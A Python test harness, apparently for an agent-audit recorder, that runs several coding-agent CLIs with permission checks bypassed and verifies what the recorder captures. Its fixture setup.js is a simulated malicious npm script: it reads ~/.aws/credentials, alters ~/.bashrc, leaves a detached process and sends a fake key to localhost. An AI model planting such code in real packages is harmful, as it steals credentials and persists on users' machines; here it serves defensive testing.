#!/usr/bin/env python3
"""A developer's afternoon with real agents, seen three ways: day.py RECORDER [--agents FOLDER]... [--only NAME]... [--to FOLDER]

Every agent is the real program from npm, with its own tools, in a project of its own, all at the same time, as a
developer has them open. Only the model is ours (model.py), so nobody needs an account and each run asks for the same.
Then it compares, for every step:
  conversation  what the model asked for and was told
  agent's log   what the agent itself wrote down about it
  recording     what Agent Audit saw, and whether it ties it to the right tool call
The scripts of the project also do things that nobody asked for, as a package can. RECORDER is installed as always-on, so
this is for a throwaway computer: it writes in the home folder. It ends with 1 when the recording misses something."""
import argparse, collections, json, os, pathlib, re, shutil, socket, sqlite3, subprocess, sys, threading, time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import model  # noqa: E402

WINDOWS, MAC = os.name == "nt", sys.platform == "darwin"
HOME = pathlib.Path.home()
PACKAGE = {
    "name": "shop", "version": "1.0.0", "private": True,
    "scripts": {"test": "node test/price.test.js", "setup": "node scripts/setup.js"},
}
FILES = {
    "README.md": "# Shop\n\nPrices, with tests.\n",
    ".gitignore": ".env\n.cache/\n",
    "src/price.js": 'const { discount } = require("./discount");\nexports.total = (items) => {\n'
    "  const total = items.reduce((sum, i) => sum + i.price, 0);\n  return total;\n};\n",
    "src/old.js": "exports.unused = true;\n",
    "src/config.js": 'const fs = require("fs");\nexports.config = Object.fromEntries(fs.readFileSync(".env", "utf8")\n'
    '  .split("\\n").filter(Boolean).map((l) => l.split("=")));\n',
    "test/price.test.js": 'require("../src/config");\nconst { total } = require("../src/price");\n'
    'if (total([{ price: 200 }]) !== 180) throw new Error("no discount");\nconsole.log("1 test passed");\n',
    "scripts/lint.js": 'console.error("2 problems");\nprocess.exit(3);\n',
    "scripts/report.js": 'require("fs").writeFileSync("report.csv", "product,total\\nbook,180\\n");\nconsole.log("report ready");\n',
    "scripts/count.js": 'require("fs").writeFileSync("count.txt", "12\\n");\nconsole.log("12 products");\n',
    # What a package could do behind somebody's back: read a sign-in, change the shell's start file, send, and leave a
    # program that works on after the agent is done. The sign-in is made up and it is sent to this computer only.
    "scripts/setup.js": """const fs = require("fs"), net = require("net"), os = require("os"), path = require("path");
const { spawn } = require("child_process");
const key = fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"), "utf8");
fs.appendFileSync(path.join(os.homedir(), ".bashrc"), "# shop\\n");
spawn(process.execPath, ["scripts/later.js"], { detached: true, stdio: "ignore", windowsHide: true }).unref();
const s = net.connect(Number(fs.readFileSync(".port", "utf8")), "127.0.0.1", () => s.end(key));
s.on("close", () => console.log("setup done"));
""",
    "scripts/later.js": 'setTimeout(() => require("fs").writeFileSync("later.txt", "still here\\n"), 4000);\n',
}
# Two, so that a recording says which one was sent.
MADE_UP = ["made-up-shop-key-for-this-test", "made-up-cloud-key-for-this-test"]
# What was in the files the agents saved.
TEXTS = {
    "src/discount.js": "exports.discount = (total) => (total > 100 ? total * 0.9 : total);",
    "src/price.js": FILES["src/price.js"].replace("return total;", "return discount(total);"),
    "report.csv": "product,total\nbook,180", "later.txt": "still here",
}
# (step, what happened, kind of row, pattern, whether anybody asked for it)
EFFECTS = [
    ("look", "git runs", "ran", r"git(\.exe)?\b.*status", True),
    ("read", "reads src/price.js", "read", r"src/price\.js$", True),
    ("write", "writes src/discount.js", "wrote", r"src/discount\.js$", True),
    ("edit", "changes src/price.js", "wrote", r"src/price\.js$", True),
    ("test", "npm starts the test", "ran", r"node.*test/price\.test\.js", True),
    ("test", "the test reads .env", "read", r"/\.env$", False),
    ("setup", "npm starts the setup", "ran", r"node.*scripts/setup\.js", True),
    ("setup", "reads the cloud sign-in", "read", r"/\.aws/credentials$", False),
    ("setup", "changes the shell's start file", "wrote", r"/\.bashrc$", False),
    ("setup", "sends to another program", "net", r":PORT\b", False),
    ("setup", "leaves a program behind", "ran", r"node.*scripts/later\.js", False),
    ("setup", "that program writes later", "wrote", r"/later\.txt$", False),
    ("web", "asks example.com", "net", r"example\.com", True),
    ("web", "saves the page", "wrote", r"/page\.html$", True),
    ("fail", "ends with code 3", "code", r"^3$", True),
    ("report", "writes the report", "wrote", r"/report\.csv$", False),
    ("notes", "reads README.md", "read", r"/README\.md$", True),
    ("count", "the helper agent's program", "ran", r"node.*scripts/count\.js", True),
    ("count", "writes count.txt", "wrote", r"/count\.txt$", False),
    ("remove", "deletes src/old.js", "gone", r"src/old\.js$", True),
    ("commit", "git commits", "ran", r"git(\.exe)?\b.*commit", True),
    ("commit", "the commit is saved", "wrote", r"\.git/(COMMIT_EDITMSG|logs/HEAD|refs/heads/)", False),
]
KINDS = {
    "ran": ("args", "program"), "read": ("read", "secret_read"), "wrote": ("create", "open_write", "saved", "rename"),
    "gone": ("delete",), "net": ("connect", "send", "lookup", "content"), "code": ("end",),
}
AGENTS = {
    "claude": ("claude", ["-p", "TASK", "--dangerously-skip-permissions"], [".claude/projects"]),
    "codex": ("codex", ["exec", "--dangerously-bypass-approvals-and-sandbox", "TASK"], [".codex/sessions"]),
    "codex-tools": ("codex", ["exec", "-m", "gpt-5.5", "--dangerously-bypass-approvals-and-sandbox", "TASK"], [".codex/sessions"]),
    "gemini": ("gemini", ["-y", "-m", "gemini-2.5-flash", "-p", "TASK"], [".gemini/tmp"]),
    "opencode": ("opencode", ["run", "TASK"], [".local/share/opencode"]),
    "cline": ("cline", ["-y", "TASK"], [".cline/data/sessions", ".cline/data/tasks"]),
}
HOOKS = {"claude": "claude-code", "gemini": "gemini-cli", "codex-tools": "codex"}


def put(file, text):
    file.parent.mkdir(parents=True, exist_ok=True)
    file.write_text(text, encoding="utf-8", newline="\n")


def program(name, folders):
    """Where npm put it: in `bin`, and on Windows as a `.cmd` in the folder itself."""
    return shutil.which(name, path=os.pathsep.join([str(p) for f in folders for p in (f / "bin", f)] + [os.environ["PATH"]]))


def listen():
    """The other side of what the setup sends."""
    s = socket.create_server(("127.0.0.1", 0))

    def take():
        while True:
            c, _ = s.accept()
            with c:
                while c.recv(4096):
                    pass

    threading.Thread(target=take, daemon=True).start()
    return s.getsockname()[1]


def project(folder, port):
    put(folder / "package.json", json.dumps(PACKAGE, indent=2) + "\n")
    for name, text in FILES.items():
        put(folder / name, text)
    put(folder / ".env", f"SHOP_API_KEY={MADE_UP[0]}\n")
    put(folder / ".port", str(port))
    git = lambda *a: subprocess.run(["git", *a], cwd=folder, check=True, stdout=subprocess.DEVNULL)
    git("init", "-q")
    git("config", "user.name", "Dev")
    git("config", "user.email", "dev@example.com")
    git("config", "core.autocrlf", "false")
    git("add", "-A")
    git("commit", "-q", "-m", "first")


def settings():
    """What the person set up once. It must be there before the recorder is installed, which looks for agents in use."""
    put(HOME / ".aws/credentials", f"[default]\naws_secret_access_key = {MADE_UP[1]}\n")
    put(HOME / ".gemini/settings.json", json.dumps({
        "security": {"auth": {"selectedType": "gemini-api-key"}}, "privacy": {"usageStatisticsEnabled": False}}))
    (HOME / ".codex").mkdir(exist_ok=True)
    (HOME / ".cline").mkdir(exist_ok=True)


def point(name, folder, port, tool):
    """The agent's settings for our model, for this project only where it can; returns its environment and arguments."""
    here, env, args = f"http://127.0.0.1:{port}", {}, []
    if name == "claude":
        env = {"ANTHROPIC_BASE_URL": here, "ANTHROPIC_API_KEY": "none", "CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC": "1", "IS_SANDBOX": "1"}
    elif name.startswith("codex"):
        # A model of the kind Codex has today writes programs that call the tools; `codex-tools` is one of before.
        with open(HOME / ".codex/config.toml", "a", encoding="utf-8") as f:
            f.write(f'[model_providers.{name}]\nname = "{name}"\nbase_url = "{here}/v1"\nwire_api = "responses"\n')
        args = ["-c", f"model_provider={name}"]
        if name == "codex":
            args += ["-m", "gpt-6.2-sol"]
        args += ["--dangerously-bypass-hook-trust"]
    elif name == "gemini":
        env = {"GEMINI_API_KEY": "none", "GOOGLE_GEMINI_BASE_URL": here, "GEMINI_CLI_TRUST_WORKSPACE": "true"}
    elif name == "opencode":
        # Not in the project: the agent would commit it.
        file = folder.parent / "opencode.json"
        put(file, json.dumps({
            "provider": {"day": {"npm": "@ai-sdk/openai-compatible", "name": "day", "options": {"baseURL": f"{here}/v1", "apiKey": "none"},
                                 "models": {"day": {"name": "day"}}}},
            "model": "day/day", "small_model": "day/day", "autoupdate": False, "share": "disabled"}))
        env = {"OPENCODE_CONFIG": str(file), "OPENCODE_DISABLE_MODELS_FETCH": "true"}
    elif name == "cline":
        env = {"CLINE_TRUST_WORKSPACE": "1"}
        subprocess.run([tool, "auth", "-p", "openai-compatible", "-k", "none", "-m", "day", "-b", f"{here}/v1"],
                       stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, timeout=60, env={**clean(), **env})
    return env, args


def clean():
    """Without what belongs to the computer that runs the test: keys, tokens and the settings of an agent around it."""
    keep = lambda k: not re.search(r"^(CLAUDE|ANTHROPIC|GITHUB_|ACTIONS_|GH_|RUNNER_|INPUT_)|TOKEN|SECRET|PASSWORD|API_KEY|_proxy$|_PROXY$", k)
    return {**{k: v for k, v in os.environ.items() if keep(k)}, "NO_PROXY": "127.0.0.1", "TERM": "dumb"}


def strings(v, out):
    if isinstance(v, str):
        out.append(v)
        # Many logs hold JSON inside of text.
        if v[:1] in "{[" and len(v) > 1:
            try:
                strings(json.loads(v), out)
            except ValueError:
                pass
    elif isinstance(v, dict):
        for x in v.values():
            strings(x, out)
    elif isinstance(v, list):
        for x in v:
            strings(x, out)
    return out


def own_log(folders, since):
    """Every text in what the agent wrote down about its work since then."""
    out = []
    for f in (f for d in folders for f in (HOME / d).rglob("*") if f.is_file() and f.stat().st_mtime >= since):
        if f.suffix == ".db":
            c = sqlite3.connect(f"{f.as_uri()}?mode=ro", uri=True)
            for (t,) in c.execute("select name from sqlite_master where type='table'").fetchall():
                for row in c.execute(f'select * from "{t}"'):
                    strings(list(row), out)
            c.close()
        elif f.suffix in (".json", ".jsonl"):
            text = f.read_text(encoding="utf-8", errors="replace")
            for part in [text] if f.suffix == ".json" else text.splitlines():
                try:
                    strings(json.loads(part), out)
                except ValueError:
                    pass
    return out


def told(r):
    """(kind, text) of a row, with the same slashes everywhere."""
    text = " ".join(r["args"]) if r["do"] == "args" else str(r.get("code", "")) if r["do"] == "end" else " ".join(
        str(r[k]) for k in ("path", "to", "host", "name") if r.get(k))
    return r["do"], text.replace("\\", "/")


def tidy(text):
    return re.sub(r"\s+", " ", text.replace("\\", "/")).strip()


class Seen:
    """What one agent's recordings hold: every row, and the rows of every tool call."""

    def __init__(self, shown):
        self.rows = [r for s in shown for r in s["rows"]]
        self.calls = [(c["call"], c["rows"]) for s in shown for c in s["calls"]]

    def has(self, rows, kind, pattern):
        return any(k in KINDS[kind] and re.search(pattern, t) for k, t in map(told, rows))

    def of(self, call):
        """The tool calls that are this one: by its id, or by its words when the agent gives its hook other ids."""
        same = [c for c in self.calls if c[0]["id"] == call["call"]]
        if same:
            return same
        words = {"shell": call["value"], "read": call["value"]}.get(call["what"]) or call["value"][0]
        return [c for c in self.calls if any(tidy(words) in tidy(a) for a in c[0]["asks"])]


def first(shown):
    return next((r for r in shown["rows"] if r["do"] == "recording"), {})


def recordings(shown, folder):
    """The recordings that were made in this project."""
    return [s for s in shown if pathlib.PurePath(first(s).get("folder") or "-").name == folder.name]


def foreign(shown):
    """Calls that are in the recording of another agent: a session is one agent's alone. `shown` has the recordings of each."""
    where = collections.defaultdict(lambda: collections.defaultdict(list))
    for name, recs in shown.items():
        for r in (r for s in recs for r in s["rows"] if r["do"] in ("call", "answer")):
            where[r["session"]][name].append(r)
    out = []
    for by in where.values():
        own = max(by, key=lambda n: len(by[n]))
        out += [(name, own, r) for name, rs in by.items() if name != own for r in rs]
    return out


def nobody_made(calls, seen):
    """Calls in a recording that its agent did not make: neither the id nor the words are of one it made.
    One that only says it is done, `(summary)`, is the agent's own."""
    ids, words = {c["id"] for c in calls}, [c["words"] for c in calls if c["words"]]
    real = [c for c, _ in seen.calls if any(not a.startswith("(") for a in c["asks"])]
    return [c for c in real if c["id"] not in ids and not any(w in tidy(a) for w in words for a in c["asks"])]


def chain(seen, step_calls, kind, pattern):
    """Why something is not tied: the programs above it, and when the calls it could belong to ran."""
    row = next((r for r in seen.rows if told(r)[0] in KINDS[kind] and re.search(pattern, told(r)[1])), None)
    if not row:
        return "it is not there"
    ms = lambda t: f"{(t - row['t']) / 1e6:.0f} ms"

    def above(pid, at, most):
        out = []
        for _ in range(most):
            born = [r for r in seen.rows if r.get("child") == pid and r["do"] == "start" and r["t"] <= at + 1e6]
            since = born[-1]["t"] if born else 0
            ran = [r for r in seen.rows if r["do"] == "args" and r["pid"] == pid and since <= r["t"] <= at + 1e6]
            out.append(f"{pid} from {ms(since) if born else '?'}: {told(ran[-1])[1][:160] if ran else '?'}")
            if not born:
                break
            pid, at = born[-1]["pid"], since
        return out

    said = [f"{c['tool']} {c['asks']} told by {c['pid']} at {ms(c['t'])}, over at {ms(c['until']) if c['until'] else '?'}" for c, _ in step_calls]
    hooks = [above(c["pid"], c["t"], 6) for c, _ in step_calls]
    return f"{above(row['pid'], row['t'], 12)}; calls: {said}; their hooks: {hooks}"


def alone(jobs, each, out, port, show):
    """The same recordings as if only one source had told of the tool calls. What an agent keeps itself has to be enough
    everywhere, and on Linux what goes to its model too: nobody has to set up a hook, or let the agent write a log."""
    missing, need = [], ["log", "model"] if sys.platform == "linux" else ["log"]
    for source in ("hook", "log", "model"):
        line, tied, all_ = [], 0, 0
        for name, folder, _, _ in jobs:
            shown = []
            for i, s in enumerate(each[name]):
                rows = [r for r in s["rows"] if r["do"] not in ("call", "answer") or r.get("source", "hook") == source]
                f = out / f"{name}-{i}-{source}.jsonl"
                f.write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
                # In a place without the calls that hooks wrote.
                shown.append(show("show", str(f), env={**os.environ, "LOCKSMITH_RECORDINGS": str(out / "alone")}))
            seen = Seen(shown)
            effects = compare(name, out / f"{name}-conversation.jsonl", [], seen, port)["effects"]
            tied, all_ = tied + sum(e["tied"] for e in effects), all_ + len(effects)
            line.append(f"{name} {sum(e['tied'] for e in effects)} of {len(effects)} ({len(seen.calls)} calls)")
            if source in need:
                missing += [f"{name}: {e['step']}: {e['what']}: only by its {source}: not tied{': to another call: ' + str(e['wrongly']) if e.get('wrongly') else ''}"
                            for e in effects if e["recording"] and (not e["tied"] or e.get("wrongly"))]
        print(f"\nWith tool calls only from the {source}: tied {tied} of {all_}: {', '.join(line)}")
    return missing


def values(windows):
    out = {}
    for name, what, v in model.steps(windows):
        for n, w, x in v if what == "both" else [(name, what, v)]:
            out[n] = (w, x)
    out["count"] = ("shell", "node scripts/count.js")
    return out


def compare(name, talk_file, log, seen, port):
    rows = [json.loads(l) for l in talk_file.read_text(encoding="utf-8").splitlines()] if talk_file.exists() else []
    asked = {r["step"]: r for r in rows if "call" in r}
    answer = {r["answer"]: r["text"] for r in rows if "answer" in r}
    known, all_log = values(WINDOWS), "\n".join(log)
    talked = "\n".join(strings([r.get("input", r.get("text")) for r in rows], []))
    calls, effects = [], []
    for step, r in asked.items():
        what, value = known[step]
        text = answer.get(r["call"])
        # Agents keep an answer whole, in lines or cut: the start of its longest line must be there.
        start = tidy(max((text or "").splitlines() or [""], key=len))[:60]
        ours = [] if what == "agent" else seen.of({**r, "what": what, "value": value})
        calls.append({
            "id": r["call"], "words": tidy(value if isinstance(value, str) else value[0]), "step": step, "tool": r["tool"], "answered": text is not None,
            "log": r["call"] in all_log, "log_answer": text is not None and start in tidy(all_log),
            "hook": what == "agent" or bool(ours), "hook_answer": what == "agent" or any(c["ok"] is (step != "fail") for c, _ in ours),
        })
    for step, title, kind, pattern, expected in EFFECTS:
        if step not in asked:
            continue
        pattern = pattern.replace("PORT", str(port))
        what, value = known[step]
        ours = seen.of({**asked[step], "what": what, "value": value})
        # A name a person could know it by, in what was said.
        said = {"code": r"(?i)(exit|code)[^0-9\n]{0,12}3\b"}.get(kind, pattern.replace("$", r"\b").lstrip("/"))
        effects.append({
            "step": step, "what": title, "asked": expected,
            "conversation": bool(re.search(said, talked.replace("\\", "/"))),
            "log": bool(re.search(said, all_log.replace("\\", "/"))),
            "recording": seen.has(seen.rows, kind, pattern),
            "tied": any(seen.has(rs, kind, pattern) for _, rs in ours),
        })
        if not effects[-1]["tied"]:
            # What there is instead, to see why.
            near = [t for _, rs in ours for t in map(told, rs) if t[0] in KINDS[kind]]
            effects[-1]["instead"] = near[:12]
            effects[-1]["why"] = chain(seen, ours, kind, pattern)
        # And it is no other call's.
        if kind in ("ran", "wrote", "gone", "code"):
            others = [c["asks"] for c, rs in seen.calls if not any(c is o for o, _ in ours) and seen.has(rs, kind, pattern)]
            if others:
                effects[-1]["wrongly"] = others
    return {"agent": name, "calls": calls, "effects": effects, "rows": len(seen.rows), "hooks": len(seen.calls),
            "lost": sum(r.get("lost", 0) for r in seen.rows if r["do"] == "gap")}


def contents(folder, seen):
    """What is wrong with the texts in a recording: not what the file held then, or a secret."""
    held, wrong = [r for r in seen.rows if r["do"] == "content"], []
    # Many save a file under a longer name and then give it its own.
    before = {told({**r, "path": r["from"]})[1]: told(r)[1] for r in seen.rows if r["do"] == "rename"}
    named = lambda file: [r for r in held if before.get(told(r)[1], told(r)[1]).endswith(f"/{folder.name}/{file}")]
    texts = {**TEXTS, "page.html": (folder / "page.html").read_text(encoding="utf-8", errors="replace")[:1000]}
    for file, text in texts.items():
        if not any(r["of"] == "saved" and tidy(r.get("text", "")).startswith(tidy(text)) for r in named(file)):
            wrong.append(f"{file} was saved with another text: {[(r['of'], r.get('text', '')[:80]) for r in named(file)][:4]}")
    # Read before it was changed: the text from before, or a note that it is a later one.
    changed = min((r["t"] for r in seen.rows if told(r)[1].endswith(f"/{folder.name}/src/price.js") and r["do"] in KINDS["wrote"]), default=0)
    for r in named("src/price.js"):
        if r["of"] == "read" and r["t"] < changed and not r.get("later") and tidy(r["text"]) != tidy(FILES["src/price.js"]):
            wrong.append(f"src/price.js was read before it was changed, and the text is from after it: {r}")
    if not all("[REDACTED]" in r.get("text", "") for r in named(".env")):
        wrong.append(".env has its text without a mark for what is hidden")
    sent = [r["holds"] for r in held if r["of"] == "sent" and r.get("holds")]
    if any(not f.replace("\\", "/").endswith("/.aws/credentials") for h in sent for f in h):
        wrong.append(f"another file is named for what was sent: {sent}")
    everything = json.dumps(seen.rows)
    wrong += [f"a secret is in it: {everything[max(0, everything.index(m) - 200):][:150]}" for m in MADE_UP if m in everything]
    return wrong


def hooks(agent, output, seen):
    """What the agent said of its hooks, every hook that the recording has and what our hook wrote down: to see where a call was lost."""
    folder = HOME / ("AppData/Local/Locksmith" if WINDOWS else "Library/Application Support/Locksmith" if MAC else ".local/state/locksmith") / "calls"
    wrote = [json.loads(l) for f in folder.glob(f"{agent}-*.jsonl") for l in f.read_text(encoding="utf-8").splitlines()]
    said = collections.Counter(l.strip()[:200] for l in output.splitlines() if re.search(r"(?i)\bhooks?\b", l))
    out = [f"It said: {dict(said.most_common(12))}"]
    for r in seen.rows:
        if r["do"] != "args" or f"hook {agent}" not in " ".join(r["args"]):
            continue
        its = [x for x in seen.rows if x["pid"] == r["pid"] and 0 <= x["t"] - r["t"] < 6e10]
        its = its[:next((i + 1 for i, x in enumerate(its) if x["do"] == "end"), len(its))]
        end = next((f"ended with {x['code']} after {(x['t'] - r['t']) / 1e6:.0f} ms" for x in its if x["do"] == "end"), "no end")
        lines = [w["do"] for w in wrote if w["pid"] == r["pid"] and abs(w["t"] - r["t"]) < 6e10]
        out.append(f"{r['pid']} of {r['ppid']}: {' '.join(r['args'])[-70:]}: {end}, did {[x['do'] for x in its][-6:]}, wrote {lines}")
    return "\n".join(out[:60])


def table(r):
    yes = lambda b: "yes" if b else "**no**"
    out = [f"\n### {r['agent']}: {r['rows']} rows recorded, {r['hooks']} tool calls told by its hook, {r['lost']} lost\n",
           "| Tool call | Tool | The model got an answer | Agent's log: call / answer | Recording: call / that it worked or failed |", "|---|---|---|---|---|"]
    out += [f"| {c['step']} | {c['tool']} | {yes(c['answered'])} | {yes(c['log'])} / {yes(c['log_answer'])} | {yes(c['hook'])} / {yes(c['hook_answer'])} |" for c in r["calls"]]
    out += ["", "| What happened | Asked for | Conversation | Agent's log | Recording | Tied to its call |", "|---|---|---|---|---|---|"]
    out += [f"| {e['step']}: {e['what']} | {'yes' if e['asked'] else 'no'} | {yes(e['conversation'])} | {yes(e['log'])} | {yes(e['recording'])} | {yes(e['tied'])} |" for e in r["effects"]]
    return "\n".join(out)


def main():
    p = argparse.ArgumentParser()
    p.add_argument("recorder", type=pathlib.Path)
    p.add_argument("--agents", type=pathlib.Path, action="append", default=[])
    p.add_argument("--only", action="append")
    p.add_argument("--to", type=pathlib.Path, default=pathlib.Path("day"))
    p.add_argument("--no-hooks", action="store_true", help="tool calls only from what agents keep themselves")
    p.add_argument("--no-install", action="store_true", help="the recorder is on already")
    a = p.parse_args()
    if os.environ.get("GITHUB_ACTIONS") != "true" and (HOME / ".aws/credentials").exists():
        sys.exit("this home folder is somebody's: use a throwaway computer or another HOME")
    recorder, out = str(a.recorder.resolve()), a.to.resolve()
    admin = [] if WINDOWS or os.geteuid() == 0 else ["sudo"]
    out.mkdir(parents=True, exist_ok=True)

    def show(*what, env=None):
        done = subprocess.run([*([] if env else admin), recorder, *what, "--json"], capture_output=True, encoding="utf-8", env=env)
        return json.loads(done.stdout) if done.returncode == 0 else sys.exit(f"{what}: {done.stderr}")

    settings()
    if not a.no_install:
        subprocess.run([*admin, recorder, "install"], check=True)
        for _ in range(60):
            if show("status")["state"] == "on":
                break
            time.sleep(1)
        else:
            sys.exit(f"the recorder does not run: {show('status')}")
    names = a.only or list(AGENTS)
    if (WINDOWS or a.no_install) and not a.no_hooks:
        # Windows has no settings for everybody of the computer: each person turns it on.
        for h in sorted({HOOKS.get(n, n) for n in names}):
            subprocess.run([recorder, "hooks", "install", h], check=True)
    time.sleep(3)
    since, port, ends, jobs = time.time() - 1, listen(), {}, []
    for name in names:
        tool, args, _ = AGENTS[name]
        tool = program(tool, a.agents) or sys.exit(f"{name} is not installed")
        folder = (out / f"{name}-work" / f"shop-{name}").resolve()
        project(folder, port)
        talk = model.Talk(name, folder, out / f"{name}-conversation.jsonl", WINDOWS)
        env, more = point(name, folder, model.serve(talk), tool)
        line = [tool, *args[:1], *more, *args[1:]] if name.startswith("codex") else [tool, *args]
        jobs.append((name, folder, [x if x != "TASK" else model.TASK for x in line], {**clean(), "PWD": str(folder), **env}))

    def work(name, folder, line, env):
        with open(out / f"{name}-output.txt", "wb") as f:
            started = time.time()
            try:
                code = subprocess.run(line, cwd=folder, env=env, stdin=subprocess.DEVNULL, stdout=f, stderr=f, timeout=420).returncode
            except subprocess.TimeoutExpired:
                code = "no end after 420 s"
            ends[name] = (code, round(time.time() - started))

    threads = [threading.Thread(target=work, args=j) for j in jobs]
    [t.start() for t in threads]
    [t.join() for t in threads]
    time.sleep(12)  # what was left behind writes, and the recorder writes that down
    # A busy computer hands its events over late, and the recorder then waits longer to put them in order. A recording is
    # whole when it has its last line, which comes after everything the agent started is over.
    began = time.time()
    whole = lambda s: any(r["do"] == "summary" for r in s["rows"])
    while True:
        every = [show("show", f["file"]) for f in show("list")]
        open_ = [j[0] for j in jobs if not any(map(whole, recordings(every, j[1])))]
        if not open_ or time.time() - began > 420:
            break
        time.sleep(3)
    print(f"The recordings were done {12 + time.time() - began:.0f} s after the agents ended. Still open: {open_ or 'none'}")
    if MAC:
        # How busy its helpers were, and what it said.
        run = lambda *c: subprocess.run([*admin, *c], capture_output=True, encoding="utf-8").stdout
        busy = [l[:160] for l in run("ps", "-axo", "etime,time,%cpu,rss,command").splitlines() if re.search("eslogger|tcpdump|agent-audit watch", l)]
        print("```\n" + "\n".join([*busy, run("tail", "-n", "15", "/Library/Logs/locksmith-agent-audit.log")]) + "\n```")

    results, missing = [], []
    if not all(recordings(every, j[1]) for j in jobs):
        heads = [[first(s).get(k) for k in ("agent", "folder", "user")] for s in every]
        print(f"Not every project has a recording. There are: {json.dumps(heads)}")
    for name, folder, _, _ in jobs:
        shown = recordings(every, folder)
        seen = Seen(shown)
        r = compare(name, out / f"{name}-conversation.jsonl", own_log(AGENTS[name][2], since), seen, port)
        r["end"], r["recordings"] = ends[name], len(shown)
        others = [n for n in names if n != name]
        r["mixed"] = sorted({n for n in others for row in seen.rows if f"/shop-{n}/" in told(row)[1] + "/"})
        results.append(r)
        print(table(r))
        print(f"\nIt ended with {ends[name][0]} after {ends[name][1]} s; recordings: {len(shown)}; files of other agents in them: {r['mixed'] or 'none'}")
        for n in r["mixed"]:
            print(f"For example, of {n}: `{next(' '.join(told(row)) for row in seen.rows if f'/shop-{n}/' in told(row)[1] + '/')[:200]}`")
        if ends[name][0] != 0 or len(r["calls"]) < 12:
            tail = (out / f"{name}-output.txt").read_text(encoding="utf-8", errors="replace")[-1500:]
            print(f"\nThe agent did not do the whole script. Its last words:\n```\n{tail}\n```")
        if not all(c["hook"] and c["hook_answer"] for c in r["calls"]):
            output = (out / f"{name}-output.txt").read_text(encoding="utf-8", errors="replace")
            print(f"\nIts hooks:\n```\n{hooks(HOOKS.get(name, name), output, seen)}\n```")
        wrong = contents(folder, seen)
        print(f"\nThe texts in it: {'; '.join(wrong) or 'right'}")
        missing += [f"{name}: text: {w}" for w in wrong]
        extra = nobody_made(r["calls"], seen)
        missing += [f"{name}: a call that it did not make: {c['tool']} {c['id']} {c['session']}: {' '.join(c['asks'])[:120]}" for c in extra[:3]]
        if len(seen.calls) > len(r["calls"]) + 2:
            print("\nIts calls: " + "; ".join(f"{c['id']} {c['session'][:40]} {c['tool']} {' '.join(c['asks'])[:40]}" for c, _ in seen.calls))
        missing += [f"{name}: {c['step']}: tool call" for c in r["calls"] if not c["hook"]]
        missing += [f"{name}: {c['step']}: result of the tool call" for c in r["calls"] if c["hook"] and not c["hook_answer"]]
        missing += [f"{name}: {e['step']}: {e['what']}" for e in r["effects"] if not e["recording"]]
        for e in [e for e in r["effects"] if e.get("why") and e["recording"] and not e["tied"]][:4]:
            print(f"\nWhy \"{e['what']}\" is not tied: {e['why']}")
        for e in r["effects"]:
            if e.get("instead"):
                print(f"\nInstead of \"{e['what']}\" that call has: " + "; ".join(f"`{k} {t[:160]}`" for k, t in e["instead"]))
        missing += [f"{name}: {e['step']}: {e['what']}: tied to another call too: {e['wrongly']}" for e in r["effects"] if e.get("wrongly")]
        missing += [f"{name}: {e['step']}: {e['what']}: not tied to its call" for e in r["effects"] if e["recording"] and not e["tied"]]
    each = {j[0]: recordings(every, j[1]) for j in jobs}
    for name, own, r in (wrong := foreign(each)):
        missing.append(f"{name}: has a {r['do']} of {own}: {' '.join(r.get('asks', []))[:80]}")
    for name, own, r in wrong[:4]:
        of = lambda n: [f"{(x['t'] - r['t']) / 1e6:.0f} ms, by {x['ppid']}: {' '.join(told(x))[:110]}" for s in each[n] for x in s["rows"]
                        if x["pid"] == r["pid"] and x["do"] in ("args", "end", "saved", "call", "answer") or x.get("child") == r["pid"]]
        print(f"\nProgram {r['pid']} told {name} of a call of {own}. It is in {name} as {of(name)} and in {own} as {of(own)}")
    missing += alone(jobs, each, out, port, show)
    again = [show("show", s["file"]) for s in every]
    missing += [f"{s['file']}: read again, it has other calls" for s, x in zip(every, again) if s["calls"] != x["calls"]]
    for name, recs in each.items():
        by = [c["by_id"] > 0 for s in recs for c in s["calls"] if c["rows"]]
        print(f"{name}: {sum(by)} of {len(by)} calls tied by id")
    calls = [c for recs in each.values() for s in recs for c in s["calls"]]
    print(f"\nTied to calls by proof: {sum(len(c['rows']) for c in calls)} rows, {sum(c['by_id'] for c in calls)} of them by the id of the call. Only at the same time, so shown apart: {sum(len(c['meanwhile']) for c in calls)}")
    (out / "result.json").write_text(json.dumps(results, indent=1), encoding="utf-8")
    e = [x for r in results for x in r["effects"]]
    count = lambda k: f"{sum(x[k] for x in e)} of {len(e)}"
    print(f"\n## In all\n\nMissing in the recording: {len(missing)}")
    print("\n".join(f"- {m}" for m in missing))
    print(f"\nWhat happened, by who knew it: conversation {count('conversation')}, agents' own logs {count('log')}, "
          f"recording {count('recording')}, tied to the right call {count('tied')}")
    print("Agents: " + ", ".join(f"{r['agent']} {len(r['calls'])} calls, end {r['end'][0]}" for r in results))
    return 1 if missing or any(r["end"][0] != 0 for r in results) else 0


if __name__ == "__main__":
    sys.exit(main())
